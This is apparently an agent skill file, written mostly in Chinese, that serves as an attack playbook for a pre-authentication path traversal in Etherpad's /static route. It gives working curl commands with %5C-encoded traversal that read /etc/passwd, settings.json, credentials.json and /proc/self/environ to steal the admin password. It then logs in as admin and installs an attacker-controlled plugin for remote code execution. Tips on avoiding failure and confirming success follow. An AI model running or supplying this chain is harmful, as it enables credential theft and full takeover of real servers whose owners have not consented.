---
name: etherpad-static-traversal-to-admin-rce
aliases: ["9001的etherpad能穿越", "协作白板读文件进后台", "静态目录能跳出去读密钥"]
description: 'Use when Etherpad (port 9001) is exposed: /static pre-auth traversal reads secrets to admin RCE.'
tags: [etherpad, path-traversal, preauth, file-read, rce, nodejs, cve-2026-114516]
---

# CVE-2026-114516 — Etherpad `/static/*` 预认证任意文件读 → 管理员 → 插件安装 RCE

预认证、零配置、默认 Linux 部署即中。读 `credentials.json` / `/proc/self/environ` 拿 admin 口令，再走 `/admin-auth/` + `/pluginfw/installer` 落地代码。

## 影响

Etherpad < **3.3.3**（2026-07-29 修复；2026-10-30 公开）。`/static/*` 路由通过 `expressPreSession` 挂载，**在认证中间件之前**。

## 机制（三步错位）

1. `src/node/utils/sanitizePathname.ts` 只在 `path.sep === '\\'`（Windows）时把 `\` 转 `/`；Linux 上反斜杠是普通文件名字节，`..\..\` 不含 path 组件，**原样通过检查**。
2. v8 对每个通配段做**一次** `decodeURIComponent`，所以 `%5C` 解成 `\` 后进 sanitizer —— 仍是普通字节。
3. `src/node/utils/Minify.ts:171-186` 在 sanitizer 之后**无条件** `filename.replace(/\\/g,'/')`，把 `..\` 变回 `../`，随后 `fs.stat`(248) / `fs.readFile`(315) 没有任何 containment 复检。

`path.join` 产出的绝对路径让 `path.resolve(ROOT_DIR, filename)` 丢弃 ROOT_DIR；POSIX 在 `/` 收敛多余 `..`，所以**不需要精确的穿越深度**。

## 打

```bash
# 1. 读文件（--path-as-is 必须，否则 curl 自己先把 .. 归一化掉）
curl --path-as-is 'http://T:9001/static/plugins/ep_etherpad-lite/static/..%5C..%5C..%5C..%5C..%5C..%5C..%5Cetc/passwd'

# 2. 掏凭据（Docker Compose 的 admin 口令在环境变量里）
curl --path-as-is 'http://T:9001/static/plugins/ep_etherpad-lite/static/..%5C..%5C..%5C..%5C..%5C..%5C..%5Cproc/self/cwd/settings.json'
curl --path-as-is 'http://T:9001/static/plugins/ep_etherpad-lite/static/..%5C..%5C..%5C..%5C..%5C..%5C..%5Cproc/self/cwd/credentials.json'
curl --path-as-is 'http://T:9001/static/plugins/ep_etherpad-lite/static/..%5C..%5C..%5C..%5C..%5C..%5C..%5Cproc/self/environ'

# 3. 换 admin session
curl -i -X POST 'http://T:9001/admin-auth/' \
  -H "Authorization: Basic $(printf 'admin:PASSWORD' | base64 -w0)"
# -> 200 + Set-Cookie: <prefix>express_sid=...

# 4. 用 express_sid 连 /pluginfw/installer 的 Socket.IO 命名空间（只校验 session.user.is_admin）
#    emit install 一个攻击者控制的 ep_* 插件；plugins.update() 会 in-process 载入其代码 -> RCE
```

## 判据

- `/etc/passwd` 明文回显 = 成立（无扩展名文件回 `Content-Type: false`，Node 强转不报错）。
- `settings.json` 里 `authentication` 段、`credentials.json` 里 `sessionKey`、`environ` 里 `ADMIN_PASSWORD` 三类高价值。
- patch 后同 path 回 404/403。

## 坑

- **`%2F` 不行**：v8 先 `decodeURIComponent` 再 `split('/')`，`%2F` 解出的 `/` 会把 `..` 暴露给 `split('/')[0] === '..'` 检查。只用 `%5C`。
- **不用 `--path-as-is` 一定失败**：curl/wget 客户端侧就归一化了。
- 穿越段多写无害：`/` 处会吸收多余 `..`。
- 插件必须命名 `ep_*` 且带合法 `package.json`，否则 `plugins.update()` 不加载。

## 来源

Neodyme advisory（2026-10-30）+ GHSA。仓内无 PoC 代码，全 curl 手工链。
